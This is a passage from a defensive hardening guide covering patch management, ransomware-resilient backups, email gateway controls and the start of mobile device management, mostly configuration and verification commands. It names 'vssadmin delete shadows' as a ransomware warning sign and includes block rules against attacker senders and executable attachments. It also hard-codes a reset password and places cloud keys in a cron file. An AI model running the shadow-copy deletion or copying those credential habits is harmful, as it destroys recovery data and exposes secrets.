Get-MpPreference | Select-Object ExclusionPath | ForEach-Object {$_.ExclusionPath}
```

Acceptable narrow exclusions:
- Database files actively written by DB engines (`.mdb`, `.ldf` for SQL Server — by process name, not extension globally)
- Build artifact directories on CI/CD servers (by specific path, not `*.exe` globally)
- Vendor-documented exclusions with justification logged

### Verification

```bash
# Linux — Test ClamAV with EICAR test file (safe — not real malware)
echo 'X5O!P%@AP[4\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*' \
  > /tmp/eicar_test.txt
clamscan /tmp/eicar_test.txt
# Expected output: /tmp/eicar_test.txt: Eicar-Signature FOUND

# Test on-access scanning (clamonacc must be running)
cat /tmp/eicar_test.txt  # Should trigger alert in /var/log/clamav/clamd.log

# Windows — test with EICAR
Invoke-WebRequest -Uri "https://www.eicar.org/download/eicar.com.txt" `
  -OutFile "$env:TEMP\eicar_test.txt"
# MDE should quarantine immediately — verify in Get-MpThreat
Get-MpThreat | Where-Object {$_.ThreatName -like "*EICAR*"}
```

### Tools

- **ClamAV** — `apt install clamav` — open source AV for Linux/macOS
- **Microsoft Defender** — built into Windows 10/11/Server 2016+ — no install needed
- **Malwarebytes** — supplemental tool for manual post-incident scanning (free version usable)
- **rkhunter** — Linux rootkit scanner (`apt install rkhunter`)
- **chkrootkit** — alternative rootkit scanner (`apt install chkrootkit`)
- **Sophos Intercept X** — commercial, strong for mixed Linux/Windows environments
- **Bitdefender GravityZone** — commercial, high detection rates, central management

---

## 75. Patch Management Program

### What it is

A patch management program is a repeatable, documented process for identifying, prioritizing, testing, applying, and verifying patches across all systems in an environment. It is not a one-off action — it is an ongoing operational discipline. The program requires vulnerability scanning to identify what is exposed, a prioritization framework to determine order of remediation, defined SLAs for different severity levels, automated patching where safe, and re-scanning to verify closure. The most exploited vulnerabilities in real-world breaches are not zero-days — they are known CVEs with patches available for months or years that organizations simply failed to apply.

### Impact

Unpatched systems are the primary attack surface for ransomware, cryptominers, and data exfiltration. Eternal Blue (MS17-010, patched March 2017) was the exploit behind WannaCry and NotPetya — both attacked systems that had not applied a patch available for two months. Log4Shell (CVE-2021-44228), ProxyLogon (CVE-2021-26855), and MOVEit (CVE-2023-34362) all followed the same pattern: patch available, exploitation began within days, breaches occurred months later at organizations that never applied the patch.

### Detection — Vulnerability Scanning

**OpenVAS / Greenbone Community Edition:**
```bash
# Install on Ubuntu (Greenbone Community Edition)
apt-get install -y gvm

# Initialize databases and feeds
gvm-setup
# Wait 15-30 minutes for NVT/SCAP/CERT feed sync

# Start services
gvm-start

# Verify setup
gvm-check-setup

# Access web interface
# Default: https://localhost:9392
# Default credentials set during gvm-setup (check output)

# Command-line scan using gvm-cli
pip install gvm-tools

# Create and run a scan via CLI
gvm-cli --gmp-username admin --gmp-password PASSWORD socket \
  --socketpath /run/gvmd/gvmd.sock \
  --xml '<get_configs/>'  # List scan configs

# Create target
gvm-cli socket --xml \
  '<create_target><name>InternalScan</name><hosts>192.168.1.0/24</hosts></create_target>'

# Create and start task (use Full and fast scan config ID)
gvm-cli socket --xml \
  '<create_task>
    <name>Internal Full Scan</name>
    <config id="daba56c8-73ec-11df-a475-002264764cea"/>
    <target id="TARGET_ID_FROM_ABOVE"/>
  </create_task>'

gvm-cli socket --xml '<start_task task_id="TASK_ID"/>'

# Get results
gvm-cli socket --xml '<get_reports report_id="REPORT_ID" filter="levels=hmlg"/>'
```

**Nessus Essentials (free, 16 IPs):**
```bash
# Download from: https://www.tenable.com/products/nessus/nessus-essentials
# Install on Linux:
dpkg -i Nessus-*.deb
systemctl start nessusd
# Access: https://localhost:8834
```

**Trivy — container and system vulnerability scanning:**
```bash
# Install
apt-get install -y trivy  # or: curl -sfL https://raw.githubusercontent.com/aquasecurity/trivy/main/contrib/install.sh | sh

# Scan a container image
trivy image nginx:latest

# Scan local filesystem
trivy fs /path/to/application

# Scan with CVSS threshold (only show HIGH and CRITICAL)
trivy image --severity HIGH,CRITICAL nginx:latest

# Output as JSON for pipeline integration
trivy image --format json --output results.json nginx:latest
```

### Remediation

**Patch prioritization matrix:**

| CVSS Score | Exploitability (EPSS >0.1) | SLA |
|------------|---------------------------|-----|
| 9.0–10.0 CRITICAL | Any | 24 hours |
| 9.0–10.0 CRITICAL | Low | 72 hours |
| 7.0–8.9 HIGH | High (EPSS >0.1) | 72 hours |
| 7.0–8.9 HIGH | Low | 7 days |
| 4.0–6.9 MEDIUM | Any | 30 days |
| 0.1–3.9 LOW | Any | 90 days |

Use EPSS (Exploit Prediction Scoring System) alongside CVSS:
```bash
# Query EPSS score for a CVE
curl -s "https://api.first.org/data/v1/epss?cve=CVE-2021-44228" | python3 -m json.tool
# High EPSS (>0.5) = actively exploited or highly likely — treat as CRITICAL regardless of CVSS
```

**Automated patching — Linux (unattended-upgrades):**
```bash
# Ubuntu/Debian
apt-get install -y unattended-upgrades apt-listchanges

# Configure
cat > /etc/apt/apt.conf.d/50unattended-upgrades << 'EOF'
Unattended-Upgrade::Allowed-Origins {
    "${distro_id}:${distro_codename}";
    "${distro_id}:${distro_codename}-security";
    "${distro_id}ESMApps:${distro_codename}-apps-security";
    "${distro_id}ESM:${distro_codename}-infra-security";
};
Unattended-Upgrade::Package-Blacklist {
    // "libc6";  // Uncomment to hold specific packages
};
Unattended-Upgrade::AutoFixInterruptedDpkg "true";
Unattended-Upgrade::MinimalSteps "true";
Unattended-Upgrade::Remove-Unused-Dependencies "true";
Unattended-Upgrade::Automatic-Reboot "false";  // Manual reboot control in production
Unattended-Upgrade::Automatic-Reboot-Time "02:00";
Unattended-Upgrade::Mail "security@company.com";
Unattended-Upgrade::MailReport "on-change";
EOF

# Enable automatic updates
cat > /etc/apt/apt.conf.d/20auto-upgrades << 'EOF'
APT::Periodic::Update-Package-Lists "1";
APT::Periodic::Download-Upgradeable-Packages "1";
APT::Periodic::AutocleanInterval "7";
APT::Periodic::Unattended-Upgrade "1";
EOF

# Test run (simulate without applying)
unattended-upgrade --dry-run --debug

# Apply immediately
unattended-upgrade -v
```

**RHEL/CentOS — dnf-automatic:**
```bash
dnf install -y dnf-automatic

# Configure /etc/dnf/automatic.conf:
sed -i 's/apply_updates = no/apply_updates = yes/' /etc/dnf/automatic.conf
sed -i 's/upgrade_type = default/upgrade_type = security/' /etc/dnf/automatic.conf

systemctl enable --now dnf-automatic.timer
systemctl status dnf-automatic.timer
```

**Windows patching — WSUS configuration (PowerShell for standalone):**
```powershell
# Configure Windows Update on standalone systems
$WUSettings = New-Object -ComObject "Microsoft.Update.AutoUpdate"
$WUSettings.Settings.NotificationLevel = 4  # Auto download and install
$WUSettings.Settings.ScheduledInstallationDay = 0   # Every day
$WUSettings.Settings.ScheduledInstallationTime = 3  # 3 AM
$WUSettings.Settings.Save()

# Install all available updates immediately (requires PSWindowsUpdate module)
Install-Module PSWindowsUpdate -Force
Get-WindowsUpdate -AcceptAll -Install -AutoReboot

# Check update history
Get-WUHistory | Select-Object -First 20 | Format-Table Title, Result, Date

# WSUS (domain environments) — configure client GPO settings:
# Computer Configuration > Administrative Templates > Windows Components > Windows Update
# - Specify intranet Microsoft update service location: http://WSUS_SERVER:8530
# - Enable client-side targeting: True
# - Configure Automatic Updates: 4 - Auto download and schedule install
```

**Patch verification — re-scan after patching:**
```bash
# Re-run OpenVAS scan against patched system
gvm-cli socket --xml '<start_task task_id="TASK_ID"/>'
# Compare results report — target CVE should no longer appear

# Confirm specific package version installed (Linux)
dpkg -l | grep openssl  # Check OpenSSL version
apt-cache policy nginx   # Check nginx installed vs available version

# Windows — verify specific KB installed
Get-HotFix -Id KB5021234  # Replace with specific KB number
Get-WindowsUpdateLog      # Full update history

# Quick check: is the vulnerable service still running old version?
openssl version
nginx -v
python3 --version
```

### Verification

```bash
# Greenbone — confirm scan ran and CVE count dropped
gvm-cli socket --xml '<get_tasks/>' | grep -A5 "TASK_NAME"

# Confirm zero CRITICAL findings after patching sprint
gvm-cli socket --xml '<get_reports filter="levels=h min_cvss_base=9"/>'
# Target: zero results for patched systems

# Lynis — system hardening audit (includes patch status indicators)
apt-get install -y lynis
lynis audit system
# Look for "Updates available" warnings in output
```

### Tools

- **OpenVAS / Greenbone** — `apt install gvm` — open source vulnerability scanner
- **Trivy** — container + filesystem scanning, CI/CD integration
- **Nessus Essentials** — free for 16 IPs, from tenable.com
- **Nuclei** — fast template-based scanner (`go install github.com/projectdiscovery/nuclei/v3/cmd/nuclei@latest`)
- **EPSS API** — `api.first.org/data/v1/epss` — exploit prediction scoring
- **PSWindowsUpdate** — PowerShell module for Windows update management
- **dnf-automatic** / **unattended-upgrades** — native OS auto-patch
- **Qualys VMDR / Rapid7 InsightVM** — commercial, enterprise-grade, agentless scanning

---

## 76. Backup and Ransomware-Resilient Recovery

### What it is

A backup is only a backup if it has been successfully restored from. The 3-2-1-1-0 rule defines the minimum acceptable backup architecture: 3 copies of data, on 2 different media types, with 1 copy offsite, 1 copy offline or immutable (air-gapped), and 0 verified errors (proven by test restoration). Ransomware operators have adapted to this — modern ransomware families spend weeks or months in an environment before detonating, using that time to locate, enumerate, and either encrypt or delete backup stores. A backup connected to the network or accessible via the same credentials as production is not an independent copy — it is a time-delayed version of the same compromise.

### Impact

A ransomware attack without a viable backup results in paying the ransom or losing the data permanently. Average ransom demands for businesses are $1M+. Recovery time from backup depends entirely on RTO/RPO design — organizations that discover their backup restoration has never been tested often find it takes 2–4x longer than planned, with corruption or missing data discovered during the crisis. Backup encryption by the attacker is specifically designed to eliminate the "just restore from backup" option.

### Detection — Assess current backup state

```bash
# Check backup job status (example: rsync-based backup)
ls -la /var/backup/ && stat /var/backup/latest/

# Check if backup target is network-accessible (bad — attacker can reach it too)
mount | grep backup  # Is backup a network mount? If yes, it's reachable during attack

# Veeam — check backup job status via PowerShell
# (Requires Veeam Backup & Replication console)
Get-VBRBackup | Select-Object Name, JobType, CreationTime | Sort-Object CreationTime -Descending

# AWS — check S3 Object Lock (WORM) status on backup bucket
aws s3api get-object-lock-configuration --bucket YOUR-BACKUP-BUCKET

# Check backup age — when was the last successful backup?
aws s3api list-objects-v2 --bucket YOUR-BACKUP-BUCKET \
  --query "sort_by(Contents,&LastModified)[-1].{Key:Key,LastModified:LastModified}"

# Check if backups are encrypted
aws s3api get-bucket-encryption --bucket YOUR-BACKUP-BUCKET
```

### Remediation

**Implement 3-2-1-1-0:**

Copy 1 — Local fast backup (restore speed):
```bash
# Daily local backup with rsync
cat > /usr/local/bin/local_backup.sh << 'EOF'
#!/bin/bash
DATE=$(date +%Y%m%d_%H%M%S)
BACKUP_DIR="/var/backup/$DATE"
SOURCE_DIRS="/etc /home /var/www /opt/app"

mkdir -p $BACKUP_DIR
rsync -avz --delete $SOURCE_DIRS $BACKUP_DIR/

# Verify backup integrity
if [ $? -eq 0 ]; then
  echo "SUCCESS: $DATE" >> /var/log/backup.log
  # Rotate: keep 14 days
  find /var/backup/ -maxdepth 1 -type d -mtime +14 -exec rm -rf {} \;
else
  echo "FAILED: $DATE" >> /var/log/backup.log
  # Alert
  mail -s "BACKUP FAILED on $(hostname)" admin@company.com < /var/log/backup.log
fi
EOF
chmod +x /usr/local/bin/local_backup.sh

# Schedule via cron
echo "0 2 * * * root /usr/local/bin/local_backup.sh" > /etc/cron.d/local-backup
```

Copy 2 — Offsite encrypted backup (different cloud region or provider):
```bash
# Using restic (encrypted, deduplicated backup tool)
apt-get install -y restic

# Initialize repository (S3 backend)
export AWS_ACCESS_KEY_ID=your_key
export AWS_SECRET_ACCESS_KEY=your_secret
export RESTIC_PASSWORD="your-strong-passphrase-stored-in-vault"

restic -r s3:s3.amazonaws.com/backup-bucket-name init

# Run backup
restic -r s3:s3.amazonaws.com/backup-bucket-name backup /etc /home /var/www

# Schedule
cat > /etc/cron.d/restic-backup << 'EOF'
0 3 * * * root AWS_ACCESS_KEY_ID=key AWS_SECRET_ACCESS_KEY=secret \
  RESTIC_PASSWORD=passphrase \
  restic -r s3:s3.amazonaws.com/backup-bucket-name backup /etc /home /var/www \
  >> /var/log/restic.log 2>&1
EOF

# Verify integrity
restic -r s3:s3.amazonaws.com/backup-bucket-name check

# Test restore (do this monthly)
restic -r s3:s3.amazonaws.com/backup-bucket-name restore latest --target /tmp/restore-test
diff -r /etc /tmp/restore-test/etc
```

**Immutable backup — AWS S3 Object Lock (WORM):**
```bash
# Create bucket with Object Lock enabled (must be done at creation time)
aws s3api create-bucket \
  --bucket immutable-backups-$(date +%s) \
  --region us-east-1 \
  --object-lock-enabled-for-bucket

# Configure default retention (Compliance mode — cannot be deleted even by root)
aws s3api put-object-lock-configuration \
  --bucket BUCKET_NAME \
  --object-lock-configuration '{
    "ObjectLockEnabled": "Enabled",
    "Rule": {
      "DefaultRetention": {
        "Mode": "COMPLIANCE",
        "Days": 30
      }
    }
  }'

# Block public access on this bucket
aws s3api put-public-access-block --bucket BUCKET_NAME \
  --public-access-block-configuration \
    "BlockPublicAcls=true,IgnorePublicAcls=true,BlockPublicPolicy=true,RestrictPublicBuckets=true"

# Use separate AWS account with write-only cross-account IAM for backup uploads
# Main account can write to the bucket but cannot delete or modify objects
# Backup account holds the only delete-capable credentials, stored offline
```

**Backup encryption (restic handles this natively; manual GPG for others):**
```bash
# Generate backup encryption key
gpg --batch --generate-key << 'EOF'
%no-protection
Key-Type: RSA
Key-Length: 4096
Subkey-Type: RSA
Subkey-Length: 4096
Name-Real: Backup Key
Name-Email: backup@company.com
Expire-Date: 1y
EOF

# Encrypt backup archive
tar czf - /path/to/backup | gpg --recipient backup@company.com --encrypt \
  --output /var/backup/backup-$(date +%Y%m%d).tar.gz.gpg

# Decrypt (during restore)
gpg --decrypt /var/backup/backup-YYYYMMDD.tar.gz.gpg | tar xzf - -C /restore/
```

**RTO/RPO calculation and documentation:**
```
RTO (Recovery Time Objective) = maximum acceptable downtime
RPO (Recovery Point Objective) = maximum acceptable data loss window

Example calculation:
- Backup frequency: every 6 hours → RPO = 6 hours (at worst, 6h of data lost)
- Restore time tested: 4 hours for full system restore → RTO = 4 hours
- Combined: system down max 10 hours from incident declaration to operational

Map to tiers:
Tier 1 (critical production): RPO 1h, RTO 2h → continuous replication required
Tier 2 (business functions): RPO 4h, RTO 8h → 4h backup frequency
Tier 3 (dev/test): RPO 24h, RTO 48h → daily backup acceptable
```

**Protect backups from ransomware pre-detonation attack:**
```bash
# Signs ransomware is targeting your backups before detonation:
# - Volume Shadow Copy deletions (vssadmin delete shadows)
# - Backup software process terminations
# - Mass file access to backup directories from unusual process

# Harden backup credentials:
# 1. Backup service account has WRITE-ONLY to backup destination
# 2. Delete/modify rights held by separate offline account
# 3. MFA required for any backup configuration changes
# 4. Backup software API protected by allowlist (specific IP only)

# Monitor for VSS deletion (Windows — create alert rule in SIEM)
# Event ID 524: Volume Shadow Copy was deleted
# Event ID 8222: Shadow copy of volume failed

# Linux: protect backup directories with immutable flag
chattr +i /var/backup/critical-config/
lsattr /var/backup/critical-config/  # Verify 'i' flag set
```

**Test restoration procedure (mandatory, monthly minimum):**
```bash
#!/bin/bash
# /usr/local/bin/backup_restore_test.sh
# Run monthly. Document results.

DATE=$(date +%Y%m%d)
TEST_DIR="/tmp/restore-test-$DATE"
mkdir -p $TEST_DIR

echo "=== Backup Restore Test: $DATE ===" | tee /var/log/restore-tests.log

# 1. Restore from most recent backup
restic -r s3:s3.amazonaws.com/backup-bucket restore latest --target $TEST_DIR 2>&1 | \
  tee -a /var/log/restore-tests.log

# 2. Verify restored files
FILE_COUNT=$(find $TEST_DIR -type f | wc -l)
echo "Files restored: $FILE_COUNT" | tee -a /var/log/restore-tests.log

# 3. Test specific critical file
if [ -f "$TEST_DIR/etc/passwd" ]; then
  echo "PASS: Critical system files present" | tee -a /var/log/restore-tests.log
else
  echo "FAIL: Critical system files MISSING — backup may be corrupt" | tee -a /var/log/restore-tests.log
  mail -s "BACKUP RESTORE TEST FAILED on $(hostname)" admin@company.com < /var/log/restore-tests.log
fi

# 4. Clean up test restore
rm -rf $TEST_DIR
echo "Test complete: $(date)" | tee -a /var/log/restore-tests.log
```

### Verification

```bash
# Verify backup integrity with restic
restic -r s3:s3.amazonaws.com/backup-bucket check --read-data-subset=5%
# --read-data-subset reads a percentage of actual backup data blocks

# Verify S3 Object Lock on an object
aws s3api get-object-retention \
  --bucket BUCKET_NAME \
  --key path/to/backup-file.tar.gz
# Expected: RetainUntilDate set, Mode: COMPLIANCE

# Verify backup encryption (restic)
restic -r s3:s3.amazonaws.com/backup-bucket snapshots
# All snapshots show encrypted = yes in repo config

# Restore test verification
cat /var/log/restore-tests.log | tail -30
# Confirm PASS on all critical files, FILE_COUNT matches expected
```

### Tools

- **restic** — `apt install restic` — encrypted, deduplicated backup; S3/B2/SFTP backends
- **Borg Backup** — `apt install borgbackup` — deduplication + encryption, LAN-optimized
- **Veeam** — commercial, industry standard for VM backup with immutable repositories
- **AWS S3 Object Lock** — built-in WORM storage, Compliance mode cannot be overridden
- **Backblaze B2** — cheap offsite S3-compatible storage, supports Object Lock
- **rsync + GPG** — simple encrypted offsite with cron
- **Velero** — Kubernetes backup (`velero.io`)
- **Rubrik / Cohesity** — enterprise immutable backup appliances

---

## 77. Email Security Gateway

### What it is

An email security gateway is the set of controls applied to inbound and outbound email to prevent phishing, business email compromise (BEC), malware delivery, and data exfiltration. The baseline layer — SPF, DKIM, and DMARC — authenticates that email claiming to be from your domain actually originates from your authorized mail servers. The next layer adds transport security (MTA-STS, DANE) to enforce TLS for SMTP connections. Above that, gateway filtering applies attachment sandboxing, URL rewriting, header analysis, and impersonation detection. The outermost layer is the user: training, reporting mechanisms, and a defined response process for live phishing campaigns. All layers are required — any single layer alone is insufficient.

### Impact

Email is the initial access vector in over 90% of ransomware attacks. Phishing bypasses technical controls by targeting human judgment. BEC (no malware, no attachment — just a convincing email from a spoofed executive email address requesting a wire transfer) causes billions in losses annually and is completely invisible to signature-based AV. A domain without DMARC enforcement allows anyone to send email that appears to come from your domain. An email gateway without attachment sandboxing delivers weaponized Office documents, PDFs, and ZIP files directly to users' inboxes.

### Detection

**SPF/DKIM/DMARC audit:**
```bash
# Check SPF record
dig TXT yourdomain.com | grep "v=spf1"
# Correct: "v=spf1 include:_spf.google.com ~all" (or hard fail -all)
# Bad: "v=spf1 +all" (passes everything) or missing entirely

# Check DKIM record
dig TXT default._domainkey.yourdomain.com
# Should return a p= key value

# Check DMARC record
dig TXT _dmarc.yourdomain.com
# Correct: "v=DMARC1; p=reject; rua=mailto:dmarc@yourdomain.com; pct=100"
# Bad: p=none (monitoring only, no enforcement) or missing entirely

# Check MTA-STS
dig TXT _mta-sts.yourdomain.com
curl https://mta-sts.yourdomain.com/.well-known/mta-sts.txt

# Online tools for comprehensive email security check:
# https://dmarcian.com/dmarc-inspector/
# https://mxtoolbox.com/SuperTool.aspx
# https://www.mail-tester.com/
```

### Remediation

**MTA-STS — enforce TLS for inbound SMTP:**
```bash
# Step 1: Create MTA-STS policy file
# Host at: https://mta-sts.yourdomain.com/.well-known/mta-sts.txt

cat > /var/www/mta-sts/.well-known/mta-sts.txt << 'EOF'
version: STSv1
mode: enforce
mx: mail.yourdomain.com
mx: mail2.yourdomain.com
max_age: 86400
EOF

# Step 2: Add DNS TXT record (add via your DNS provider)
# _mta-sts.yourdomain.com  TXT  "v=STSv1; id=20240101000000Z"
# Update the id= value any time you change the policy

# Step 3: Add TLS-RPT reporting record
# _smtp._tls.yourdomain.com  TXT  "v=TLSRPTv1; rua=mailto:tls-reports@yourdomain.com"
```

**DANE — DNS-based Authentication of Named Entities (requires DNSSEC):**
```bash
# DANE requires DNSSEC-signed DNS zones — implement DNSSEC first
# Then publish TLSA records for your MX servers

# Generate TLSA record from your mail server certificate
openssl s_client -starttls smtp -connect mail.yourdomain.com:25 2>/dev/null | \
  openssl x509 -pubkey -noout | \
  openssl pkey -pubin -outform DER | \
  openssl dgst -sha256 -hex

# DNS record format:
# _25._tcp.mail.yourdomain.com. TLSA 3 1 1 [hash_from_above]
```

**BIMI — Brand Indicators for Message Identification:**
```bash
# BIMI requires DMARC at p=quarantine or p=reject
# Then publish a BIMI record pointing to your SVG logo

# DNS TXT record:
# default._bimi.yourdomain.com  TXT  "v=BIMI1; l=https://yourdomain.com/logo.svg; a=self"
# Logo must be an SVG file, square, brand logo only
# VMC (Verified Mark Certificate) required for major mailbox providers ($1,200/year via Entrust/DigiCert)
```

**Postfix rate limiting and header hardening:**
```bash
# /etc/postfix/main.cf — add rate limiting for inbound
smtpd_client_connection_rate_limit = 50
smtpd_client_message_rate_limit = 100
smtpd_recipient_limit = 100
anvil_rate_time_unit = 60s

# Block common spam/phishing header patterns
# /etc/postfix/header_checks
cat > /etc/postfix/header_checks << 'EOF'
/^Received: from (localhost|127\.0\.0\.1)/   REJECT Forged localhost header
/^X-Mailer: The Bat!/                         REJECT Commonly abused mailer
/^Content-Type: .*name=".*\.(exe|scr|bat|pif|com|cmd)"/  REJECT Executable attachment
EOF

postmap /etc/postfix/header_checks
echo "header_checks = regexp:/etc/postfix/header_checks" >> /etc/postfix/main.cf
postfix reload
```

**Microsoft 365 — anti-phishing and safe links via PowerShell:**
```powershell
# Connect to Exchange Online
Install-Module ExchangeOnlineManagement -Force
Connect-ExchangeOnline -UserPrincipalName admin@yourdomain.com

# Configure anti-phishing policy (impersonation protection)
New-AntiPhishPolicy -Name "OrgAntiPhishPolicy" `
  -EnableOrganizationDomainsProtection $true `
  -EnableMailboxIntelligence $true `
  -EnableMailboxIntelligenceProtection $true `
  -MailboxIntelligenceProtectionAction MoveToJmf `
  -EnableSpoofIntelligence $true `
  -AuthenticationFailAction MoveToJmf `
  -EnableUnauthenticatedSender $true

# Create anti-phishing rule (assign to all users)
New-AntiPhishRule -Name "OrgAntiPhishRule" `
  -AntiPhishPolicy "OrgAntiPhishPolicy" `
  -RecipientDomainIs yourdomain.com `
  -Priority 0

# Enable Safe Links (URL rewriting and scanning at click time)
New-SafeLinksPolicy -Name "OrgSafeLinksPolicy" `
  -EnableSafeLinksForEmail $true `
  -EnableSafeLinksForTeams $true `
  -ScanUrls $true `
  -EnableForInternalSenders $true `
  -DeliverMessageAfterScan $true `
  -AllowClickThrough $false

New-SafeLinksRule -Name "OrgSafeLinksRule" `
  -SafeLinksPolicy "OrgSafeLinksPolicy" `
  -RecipientDomainIs yourdomain.com

# Enable Safe Attachments (sandbox detonation before delivery)
New-SafeAttachmentPolicy -Name "OrgSafeAttachPolicy" `
  -Action DynamicDelivery `
  -Redirect $false `
  -Enable $true

New-SafeAttachmentRule -Name "OrgSafeAttachRule" `
  -SafeAttachmentPolicy "OrgSafeAttachPolicy" `
  -RecipientDomainIs yourdomain.com

# Configure anti-spam (aggressive for high-risk orgs)
Set-HostedContentFilterPolicy -Identity Default `
  -SpamAction MoveToJmf `
  -HighConfidenceSpamAction Quarantine `
  -PhishSpamAction Quarantine `
  -HighConfidencePhishAction Quarantine `
  -BulkSpamAction MoveToJmf `
  -BulkThreshold 5
```

**Google Workspace — anti-phishing policies:**
```
Admin Console > Apps > Google Workspace > Gmail > Safety
- Attachments: Enable enhanced pre-delivery message scanning
- Links and external images: Enable shortening link detection
- Spoofing and authentication: Enable all protection options
- Quarantine suspicious emails (not deliver)
```

**Live phishing campaign response procedure:**

When a phishing campaign hits your organization:
```bash
# Step 1: Identify scope (M365)
# Search for emails from the malicious sender
# Security Center > Threat Explorer > search sender domain

# Step 2: Block sender and domain immediately (M365 PowerShell)
Connect-ExchangeOnline -UserPrincipalName admin@yourdomain.com
New-TenantAllowBlockListItems -ListType Sender \
  -Entries "evil@attacker.com","*@attackerdomain.com" \
  -Block -NoExpiration

# Step 3: Soft-delete all delivered instances from mailboxes
# This removes from user inbox without purging (recoverable for forensics)
Search-Mailbox -SearchQuery "From:evil@attacker.com" `
  -DeleteContent -Force -SearchDumpster

# Step 4: Notify affected users
# Identify who received and potentially clicked
# Pull click telemetry from Safe Links report
Get-UrlTrace -RecipientAddress user@yourdomain.com | \
  Where-Object {$_.Url -like "*attackerdomain.com*"}

# Step 5: Check for credential compromise
# For any user who clicked: force password reset + revoke sessions
Revoke-MgUserSignInSession -UserId user@yourdomain.com
Update-MgUser -UserId user@yourdomain.com -PasswordProfile @{
  ForceChangePasswordNextSignIn = $true
  Password = "TempP@ssw0rd123!"
}

# Step 6: Report domain to abuse (automate with PhishTank / Google SafeBrowsing API)
curl -X POST "https://safebrowsing.googleapis.com/v4/threatMatches:find?key=API_KEY" \
  -H "Content-Type: application/json" \
  -d '{"client":{"clientId":"yourorg","clientVersion":"1.0"},"threatInfo":{"threatTypes":["SOCIAL_ENGINEERING"],"platformTypes":["ANY_PLATFORM"],"threatEntryTypes":["URL"],"threatEntries":[{"url":"https://attackerdomain.com/phish"}]}}'
```

**User reporting workflow:**
```
1. Deploy "Report Phishing" button:
   - M365: Microsoft Report Message add-in (free, deploys via admin center)
   - Google Workspace: Phishing Reporter by Cofense or Google's built-in

2. Reported emails flow to:
   - Dedicated mailbox: phishing@yourdomain.com
   - Automated triage: attach to SIEM via webhook or script

3. SLA for triage:
   - Suspicious email reported → analyst reviews within 4h
   - Confirmed phishing → block and notify within 1h
   - Mass campaign (5+ reports same sender) → immediate escalation

4. User feedback: close the loop — tell reporters what happened
   "The email you reported was a phishing attack. It has been removed from all mailboxes."
```

### Verification

```bash
# Test SPF alignment — send test email from unauthorized server
# Check received email headers for SPF fail/pass result

# Test DMARC enforcement
# Use: https://www.learndmarc.com/ or send from unaligned source
# With p=reject: email should not arrive

# Test MTA-STS enforcement
swaks --to test@yourdomain.com --server mail.yourdomain.com --port 25 --tls
# Should succeed with TLS; without TLS should be rejected

# M365 — verify Safe Links is rewriting URLs
# Send test email with http://example.com link
# In received email, link should become: https://nam.safelinks.protection.outlook.com/?url=...

# Check DMARC reports arriving
ls -la /var/mail/dmarc-reports/ || echo "Check your rua= reporting inbox"

# Security Score check (M365)
# security.microsoft.com > Secure Score — track baseline and improvement
```

### Tools

- **dmarcian** — DMARC record builder, monitoring, report parsing (free tier)
- **MXToolbox** — `mxtoolbox.com` — SPF/DKIM/DMARC/MTA-STS DNS audit
- **Postfix** — MTA with rate limiting and header filtering
- **swaks** — `apt install swaks` — SMTP testing tool
- **Microsoft Report Message** — user phishing report add-in (free, M365 admin center)
- **ExchangeOnlineManagement PowerShell module** — M365 policy management
- **Proofpoint Essentials / Mimecast** — commercial email gateway for M365 and G-Suite
- **mail-tester.com** — sends test email, scores deliverability and security config

---

## 78. Mobile Device Management (MDM)

### What it is

Mobile Device Management (MDM) is the framework for enrolling, configuring, monitoring, and remotely controlling mobile devices (smartphones and tablets) that access corporate resources. An unmanaged personal or corporate mobile device connecting to corporate Wi-Fi, email, VPNs, or cloud applications represents a complete bypass of every other security control you have implemented. The device has access to corporate email (and therefore credentials, sensitive data, phishing attack surface), connects to the corporate network creating a lateral movement ingress point, and stores cached credentials that can be extracted if the device is lost, stolen, or compromised by a malicious application. MDM closes this gap by enforcing baseline security posture on every enrolled device as a condition of corporate access.

### Impact

An unmanaged mobile device is an attacker's dream scenario: it bypasses network access controls, it carries multi-account app credentials cached in clear (or weakly encrypted) storage, it can exfiltrate gigabytes of data over mobile data networks completely invisible to corporate DLP controls, and it has no endpoint detection. Corporate email accessed on an unmanaged phone means phishing links click through without Safe Links protection. A lost phone without screen lock or remote wipe capability is equivalent to handing an attacker a fully logged-in workstation with access to all your SaaS apps. The rise of MDM-bypass techniques (enrollment profile spoofing, jailbreak/root) is a secondary risk — MDM is not a silver bullet, but unmanaged is strictly worse.

### Detection — Assess current mobile security posture

```bash
# Microsoft Intune — check enrolled vs unenrolled devices (PowerShell)
Install-Module Microsoft.Graph.Intune -Force
Connect-MSGraph

# Get all enrolled devices
Get-IntuneManagedDevice | Select-Object deviceName, operatingSystem,
  complianceState, isEncrypted, lastSyncDateTime | Format-Table

# Find non-compliant devices
Get-IntuneManagedDevice | Where-Object {$_.complianceState -eq "noncompliant"} | \
  Select-Object deviceName, userDisplayName, operatingSystem, complianceState

# Find devices that haven't synced in 30 days (stale/lost)
$staleDate = (Get-Date).AddDays(-30)
Get-IntuneManagedDevice | Where-Object {
  [datetime]$_.lastSyncDateTime -lt $staleDate
} | Select-Object deviceName, lastSyncDateTime, userDisplayName
```

**Identify unmanaged devices on corporate Wi-Fi (network-side detection):**
```bash
# Check RADIUS/802.1X logs for devices authenticating without valid MDM certificate
# If using Cisco ISE or similar NAC: review posture reports for non-compliant endpoints

# DHCP log review — identify mobile device OS fingerprints not in MDM inventory
cat /var/log/dhcp.log | grep -E "DHCP REQUEST" | \
  awk '{print $7}' | sort | uniq -c | sort -rn | head -30

# Compare against MDM device inventory — any MAC addresses not enrolled?
```

### Remediation

**Microsoft Intune — Corporate Device Enrollment and Policy:**
```powershell
# Prerequisites: Azure AD P1, Microsoft 365 Business Premium or Intune standalone license

# Step 1: Configure enrollment restrictions
# Intune Portal (endpoint.microsoft.com) > Devices > Enrollment restrictions
# Set: Block personal devices OR require corporate device enrollment only

# Step 2: Create compliance policies (PowerShell via Graph API)
Connect-MgGraph -Scopes "DeviceManagementConfiguration.ReadWrite.All"

# Create iOS compliance policy
$iosPolicy = @{
  "@odata.type" = "#microsoft.graph.iosCompliancePolicy"
  displayName = "iOS Corporate Compliance"
  passcodeRequired = $true
  passcodeMinimumLength = 6
  passcodeMinutesOfInactivityBeforeLock = 5
  passcodeExpirationDays = 90
  securityBlockJailbrokenDevices = $true  # Deny jailbroken devices
  storageRequireEncryption = $true
  managedEmailProfileRequired = $true
}
New-MgDeviceManagementDeviceCompliancePolicy -BodyParameter $iosPolicy

# Create Android compliance policy
$androidPolicy = @{
  "@odata.type" = "#microsoft.graph.androidCompliancePolicy"
